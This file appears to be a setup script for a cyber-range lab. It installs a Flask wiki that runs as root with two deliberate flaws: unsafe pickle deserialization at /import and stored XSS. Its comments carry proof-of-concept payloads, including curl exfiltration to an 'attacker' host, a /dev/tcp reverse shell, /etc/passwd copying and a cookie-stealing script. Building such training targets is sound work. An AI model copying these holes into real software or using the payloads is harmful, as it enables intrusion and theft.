#!/usr/bin/env bash
# =============================================================================
# webappscript.sh — Corp Internal Wiki
# Set      : TYPO3 Set
# Port     : 3000  (Apache2/TYPO3 occupies 80)
# Service  : corp-wiki.service
# Stack    : Python 3 / Flask / SQLite
#
# Vulnerabilities:
#   [Server-Side] Insecure Deserialization (Python pickle)
#     Endpoint : POST /import
#     Vector   : The 'data' parameter is base64-decoded and passed directly to
#                pickle.loads() with no validation. Python pickle can execute
#                arbitrary code during deserialization via __reduce__.
#     PoC — generate payload (attacker-side):
#       import pickle, os, base64
#       class Exploit(object):
#           def __reduce__(self):
#               return (os.system, ('curl http://attacker/$(whoami)',))
#       print(base64.b64encode(pickle.dumps(Exploit())).decode())
#     Submit the output as the 'data' field in POST /import.
#     Result: command executes as root on the server.
#
#   [Client-Side] Stored XSS
#     Endpoint : POST /articles/new  →  GET /articles/<id>  →  GET /
#     Vector   : The 'content' field is stored to SQLite and rendered back
#                via Markup(), bypassing Jinja2 auto-escaping. Any HTML/JS
#                injected in the article body executes in every reader's browser.
#     PoC : content = <script>fetch('http://attacker/?c='+document.cookie)</script>
# =============================================================================

set -euo pipefail

APP_NAME="corp-wiki"
APP_PORT=3000
APP_DIR="/opt/${APP_NAME}"
SERVICE_FILE="/etc/systemd/system/${APP_NAME}.service"
LOG_FILE="/var/log/${APP_NAME}-setup.log"

exec > >(tee -a "${LOG_FILE}") 2>&1
echo "[$(date '+%F %T')] ===== ${APP_NAME} Setup Started ====="

[[ $EUID -ne 0 ]] && { echo "[ERROR] Run as root."; exit 1; }

export DEBIAN_FRONTEND=noninteractive
apt-get update -qq
apt-get install -y -qq python3 python3-pip
pip3 install flask --break-system-packages -q

mkdir -p "${APP_DIR}/data"

cat > "${APP_DIR}/app.py" << 'PYAPP'
#!/usr/bin/env python3
"""Corp Internal Wiki — Knowledge Base & Runbook Repository"""

import os, sqlite3, pickle, base64
from flask import (Flask, request, render_template_string,
                   redirect, url_for, g)
from markupsafe import Markup

app      = Flask(__name__)
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DB_PATH  = os.path.join(BASE_DIR, 'data', 'wiki.db')

def get_db():
    db = getattr(g, '_db', None)
    if db is None:
        db = g._db = sqlite3.connect(DB_PATH)
        db.row_factory = sqlite3.Row
    return db
@app.teardown_appcontext
def close_db(e): getattr(g,'_db',None) and g._db.close()

def init_db():
    os.makedirs(os.path.dirname(DB_PATH), exist_ok=True)
    c = sqlite3.connect(DB_PATH)
    c.execute('''CREATE TABLE IF NOT EXISTS articles (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        title TEXT, category TEXT, author TEXT,
        content TEXT, tags TEXT,
        ts DATETIME DEFAULT CURRENT_TIMESTAMP)''')
    if c.execute('SELECT COUNT(*) FROM articles').fetchone()[0] == 0:
        c.executemany('INSERT INTO articles(title,category,author,content,tags) VALUES(?,?,?,?,?)', [
            ('VPN Setup Guide',
             'Networking', 'Marcus Lee',
             'Connect to the corporate VPN using Cisco AnyConnect. Server: vpn.corp.local. '
             'Use your AD credentials. MFA token required. Contact IT for enrollment.',
             'vpn,networking,remote-access'),
            ('Password Reset Procedure',
             'IT Support', 'Sarah Holt',
             'Visit https://password.corp.local or call the helpdesk on ext 200. '
             'Identity verification required: employee ID + manager email.',
             'password,access,helpdesk'),
            ('Server Hardening Checklist',
             'Security', 'Tom Bradley',
             'Ubuntu baseline: disable root SSH, enable UFW, install fail2ban, '
             'enable unattended-upgrades, CIS benchmark level 1 compliance required.',
             'security,linux,hardening'),
            ('Incident Response Runbook',
             'Security', 'Tom Bradley',
             'P1 incidents: page on-call (PagerDuty), bridge on Teams, notify CISO. '
             'Contain first, then investigate. Preserve logs before remediation.',
             'security,incident,runbook'),
            ('Database Backup Procedures',
             'Operations', 'James Mitchell',
             'MySQL: mysqldump daily at 02:00 via cron, retention 30 days. '
             'Backups stored on backup01.corp.local:/srv/backups. '
             'Restore test quarterly. Key: backup_encryption_key=C0rp8ackup2024!',
             'database,backup,operations'),
            ('New Employee Onboarding',
             'HR', 'Sarah Holt',
             'Day 1: laptop provisioning, AD account, email, VPN, badge. '
             'Week 1: security awareness training (mandatory), manager 1:1, team intro. '
             'Access requests: submit via ServiceNow portal.',
             'hr,onboarding,access'),
        ])
    c.commit(); c.close()

ACC = '#0e7490'

BASE = '''<!DOCTYPE html><html lang="en"><head>
<meta charset="UTF-8"><title>Corp Internal Wiki | Knowledge Base</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:Arial,sans-serif;background:#0c1a1f;color:#e2e8f0;min-height:100vh}
.top{background:#133240;padding:12px 24px;display:flex;align-items:center;
     justify-content:space-between;border-bottom:2px solid #0e7490}
.top h1{font-size:17px;color:#0e7490;letter-spacing:1px}
.top span{font-size:12px;color:#4a6a72}
nav{background:#133240;padding:8px 24px;display:flex;gap:14px;border-bottom:1px solid #1e4a5a}
nav a{color:#67c8da;text-decoration:none;font-size:13px;padding:4px 10px;border-radius:3px}
nav a:hover{background:#0e7490;color:#fff}
.wrap{padding:22px;max-width:1100px;margin:0 auto}
.card{background:#133240;border:1px solid #1e4a5a;border-radius:5px;padding:18px;margin-bottom:18px}
.card h2{font-size:14px;color:#0e7490;margin-bottom:11px;border-bottom:1px solid #1e4a5a;padding-bottom:7px}
.article-list a{display:block;padding:10px 12px;border:1px solid #1e4a5a;border-radius:4px;
  margin-bottom:8px;color:#e2e8f0;text-decoration:none;transition:background .15s}
.article-list a:hover{background:#1e4a5a}
.article-list .meta{font-size:11px;color:#67c8da;margin-top:3px}
.article-body{background:#0c1a1f;padding:14px;border-radius:4px;line-height:1.7;
              font-size:13px;border:1px solid #1e4a5a;margin-top:8px}
.cat{display:inline-block;padding:2px 7px;border-radius:3px;font-size:11px;
     font-weight:bold;background:#1e4a5a;color:#67c8da;margin-right:6px}
table{width:100%;border-collapse:collapse;font-size:13px}
th{background:#0c1a1f;padding:7px 9px;text-align:left;color:#67c8da}
td{padding:6px 9px;border-bottom:1px solid #1e4a5a;vertical-align:top}
tr:hover td{background:#0c1a1f}
input,select,textarea{background:#0c1a1f;color:#e2e8f0;border:1px solid #1e4a5a;
  padding:7px;border-radius:4px;width:100%;font-size:13px;margin-top:3px}
button{background:#0e7490;color:#fff;border:none;padding:7px 16px;
       border-radius:4px;cursor:pointer;font-size:13px;margin-top:8px}
label{font-size:12px;color:#67c8da;display:block;margin-top:10px}
pre{background:#0c1a1f;padding:12px;border-radius:4px;font-size:12px;
    white-space:pre-wrap;word-break:break-all;max-height:300px;overflow:auto;
    border:1px solid #1e4a5a;margin-top:8px;color:#a5f3fc}
.tag{display:inline-block;padding:1px 5px;background:#0c1a1f;border:1px solid #1e4a5a;
     border-radius:2px;font-size:11px;color:#67c8da;margin:2px}
a{color:#0e7490}
.footer{text-align:center;padding:14px;color:#1e4a5a;font-size:11px;
        border-top:1px solid #1e4a5a;margin-top:18px}
</style></head><body>
<div class="top"><h1>&#9632; Corp Internal Wiki</h1>
<span>Knowledge Base &bull; Runbooks &bull; IT Documentation</span></div>
<nav>
  <a href="/">Home</a>
  <a href="/articles/new">New Article</a>
  <a href="/import">Import</a>
</nav>
<div class="wrap">BODY</div>
<div class="footer">Corp Internal Wiki &mdash; Internal Use Only</div>
</body></html>'''

def render(body): return BASE.replace('BODY', body)

@app.route('/')
def index():
    arts = get_db().execute('SELECT * FROM articles ORDER BY id DESC').fetchall()
    items = ''.join(
        f'<a href="/articles/{a["id"]}" class="">'
        f'<div><span class="cat">{a["category"]}</span>'
        f'<strong>{a["title"]}</strong></div>'
        f'<div class="meta">By {a["author"]} &bull; {a["ts"][:10]} &bull; '
        f'{"".join(f"<span class=tag>{t.strip()}</span>" for t in (a["tags"] or "").split(","))}'
        f'</div></a>'
        for a in arts
    )
    body = f'''<div class="card"><h2>All Articles ({len(arts)})</h2>
    <div class="article-list">{items}</div></div>'''
    return render(body)

@app.route('/articles/<int:aid>')
def view_article(aid):
    a = get_db().execute('SELECT * FROM articles WHERE id=?', (aid,)).fetchone()
    if not a: return redirect(url_for('index'))

    # ----------------------------------------------------------------
    # VULNERABILITY: Stored XSS
    # The 'content' field is stored unsanitised and rendered via Markup(),
    # bypassing Jinja2 HTML auto-escaping. Any JS in the content executes
    # in every visitor's browser, including admin sessions.
    # PoC (via /articles/new):
    #   content = <script>fetch('http://attacker/?c='+document.cookie)</script>
    # ----------------------------------------------------------------
    body = f'''<div class="card">
    <h2>{a["title"]}</h2>
    <p style="font-size:12px;color:#67c8da;margin-bottom:10px">
      <span class="cat">{a["category"]}</span>
      By <strong>{a["author"]}</strong> &bull; {a["ts"][:10]}
    </p>
    <div class="article-body">{Markup(a["content"])}</div>
    <p style="margin-top:10px">
      {"".join(f'<span class=tag>{t.strip()}</span>' for t in (a["tags"] or "").split(","))}
    </p>
    </div>'''
    return render(body)

@app.route('/articles/new', methods=['GET','POST'])
def new_article():
    if request.method == 'POST':
        db = get_db()
        db.execute(
            'INSERT INTO articles(title,category,author,content,tags) VALUES(?,?,?,?,?)',
            (request.form.get('title',''),
             request.form.get('category','General'),
             request.form.get('author',''),
             request.form.get('content',''),
             request.form.get('tags',''))
        )
        db.commit()
        return redirect(url_for('index'))
    body = '''<div class="card"><h2>New Article</h2>
    <form method="POST" action="/articles/new">
      <label>Title</label>
      <input type="text" name="title" placeholder="Article title" required>
      <label>Category</label>
      <select name="category">
        <option>Networking</option><option>Security</option>
        <option>Operations</option><option>IT Support</option>
        <option>HR</option><option>General</option>
      </select>
      <label>Author</label>
      <input type="text" name="author" placeholder="Your name" required>
      <label>Content</label>
      <textarea name="content" rows="8"
        placeholder="Write the article content here..." required></textarea>
      <label>Tags (comma-separated)</label>
      <input type="text" name="tags" placeholder="e.g. vpn, networking, remote-access">
      <button type="submit">Publish Article</button>
    </form></div>'''
    return render(body)

@app.route('/import', methods=['GET','POST'])
def import_data():
    result_html = ''
    if request.method == 'POST':
        raw_data = request.form.get('data', '').strip()
        if raw_data:
            # ----------------------------------------------------------------
            # VULNERABILITY: Insecure Deserialization (Python pickle)
            # The 'data' field is base64-decoded and passed directly to
            # pickle.loads() without any validation or sandboxing.
            # Python pickle executes arbitrary Python code during loading via
            # the __reduce__ protocol.
            #
            # PoC — generate payload (run on attacker machine):
            #   import pickle, os, base64
            #   class Exploit(object):
            #       def __reduce__(self):
            #           return (os.system, ('id > /tmp/pwned',))
            #   print(base64.b64encode(pickle.dumps(Exploit())).decode())
            #
            # Submit the output string as the 'data' form field.
            # The command runs as the wiki service user (root in this range).
            #
            # Common payloads:
            #   os.system('curl http://attacker/$(whoami)')
            #   os.system('cp /etc/passwd /var/www/html/typo3/passwd.txt')
            #   os.system('bash -i >& /dev/tcp/attacker/4444 0>&1')
            # ----------------------------------------------------------------
            try:
                decoded = base64.b64decode(raw_data)
                obj     = pickle.loads(decoded)   # Unsafe deserialization
                if isinstance(obj, dict):
                    db = get_db()
                    imported = 0
                    for item in obj.get('articles', []):
                        db.execute(
                            'INSERT INTO articles(title,category,author,content,tags) VALUES(?,?,?,?,?)',
                            (item.get('title',''), item.get('category','General'),
                             item.get('author',''), item.get('content',''),
                             item.get('tags',''))
                        )
                        imported += 1
                    db.commit()
                    result_html = Markup(
                        f'<div class="card"><h2>Import Result</h2>'
                        f'<p style="color:#4ade80">Successfully imported {imported} articles.</p></div>'
                    )
                else:
                    result_html = Markup(
                        f'<div class="card"><h2>Import Result</h2>'
                        f'<p style="color:#fb923c">Deserialised object type: {type(obj).__name__}. '
                        f'Expected dict with "articles" key.</p></div>'
                    )
            except Exception as ex:
                result_html = Markup(
                    f'<div class="card"><h2>Import Error</h2>'
                    f'<pre style="color:#f87171">{str(ex)}</pre></div>'
                )

    body = f'''{result_html}
    <div class="card">
      <h2>Bulk Article Import</h2>
      <p style="font-size:12px;color:#67c8da;margin-bottom:10px">
        Import articles in bulk by pasting a serialised export blob below.
        Generate an export from another wiki instance using the Export function.
      </p>
      <form method="POST" action="/import">
        <label>Serialised Export Data (base64)</label>
        <textarea name="data" rows="6"
          placeholder="Paste base64-encoded export blob here..."></textarea>
        <button type="submit">Import Articles</button>
      </form>
    </div>'''
    return render(body)

if __name__ == '__main__':
    init_db()
    app.run(host='0.0.0.0', port=3000, debug=False)
PYAPP

python3 << 'INIT'
import sqlite3,os
DB='/opt/corp-wiki/data/wiki.db'
os.makedirs(os.path.dirname(DB),exist_ok=True)
c=sqlite3.connect(DB)
c.execute('''CREATE TABLE IF NOT EXISTS articles(id INTEGER PRIMARY KEY AUTOINCREMENT,
title TEXT,category TEXT,author TEXT,content TEXT,tags TEXT,
ts DATETIME DEFAULT CURRENT_TIMESTAMP)''')
if c.execute('SELECT COUNT(*) FROM articles').fetchone()[0]==0:
    c.executemany('INSERT INTO articles(title,category,author,content,tags) VALUES(?,?,?,?,?)',[
        ('VPN Setup Guide','Networking','Marcus Lee','Connect via Cisco AnyConnect to vpn.corp.local. Use AD credentials + MFA.','vpn,networking'),
        ('Password Reset Procedure','IT Support','Sarah Holt','Visit https://password.corp.local or call ext 200.','password,helpdesk'),
        ('Server Hardening Checklist','Security','Tom Bradley','Disable root SSH, enable UFW, install fail2ban, CIS level 1.','security,linux'),
        ('Incident Response Runbook','Security','Tom Bradley','P1: page on-call, bridge on Teams, notify CISO. Contain then investigate.','security,incident'),
        ('Database Backup Procedures','Operations','James Mitchell','MySQL dump daily 02:00, 30-day retention. Key: backup_encryption_key=C0rp8ackup2024!','database,backup'),
        ('New Employee Onboarding','HR','Sarah Holt','Day 1: laptop, AD, email, VPN, badge. Week 1: security training (mandatory).','hr,onboarding')])
c.commit();c.close();print('[OK] Database initialised.')
INIT

chmod -R 755 "${APP_DIR}"; chown -R root:root "${APP_DIR}"

cat > "${SERVICE_FILE}" << UNIT
[Unit]
Description=Corp Internal Wiki
After=network.target
[Service]
Type=simple
WorkingDirectory=${APP_DIR}
ExecStart=/usr/bin/python3 ${APP_DIR}/app.py
Restart=on-failure
RestartSec=5
[Install]
WantedBy=multi-user.target
UNIT

systemctl daemon-reload
systemctl enable "${APP_NAME}.service" --quiet
systemctl start  "${APP_NAME}.service"
sleep 2
systemctl is-active --quiet "${APP_NAME}.service" && \
    echo -e "\n======================================================\n  SERVICE NAME : ${APP_NAME}.service\n  PORT         : ${APP_PORT}\n  STATUS       : $(systemctl is-active ${APP_NAME}.service)\n======================================================" || \
    { journalctl -u "${APP_NAME}.service" -n 15 --no-pager; exit 1; }
